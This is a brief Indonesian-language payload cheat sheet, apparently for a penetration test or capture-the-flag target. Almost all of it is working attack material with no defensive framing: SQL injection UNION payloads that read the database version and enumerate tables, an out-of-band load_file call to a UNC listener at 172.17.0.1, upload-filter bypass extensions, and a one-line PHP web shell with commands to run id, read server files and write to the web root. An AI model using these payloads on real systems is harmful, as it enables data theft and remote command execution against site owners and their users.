# Payload

Union (2 kolom): `a' UNION SELECT 1,@@version-- -`
Baca tabel: `a' UNION SELECT 1,GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()-- -`
OOB (UNC listener): `a' UNION SELECT 1,load_file('\\\\172.17.0.1\\8899\\x')-- -`
Ekstensi saat filter: `sh.php5`, `sh.phtml`, `sh.phar`, `sh.php.jpg` (cek Content-Type server)
Shell minimal: `<?php echo "SHELL-OK ".shell_exec($_GET["c"]);`
Dampak: `?c=id`, `?c=cat /var/www/html/index.php`, `?c=echo ok > /var/www/html/p.txt`
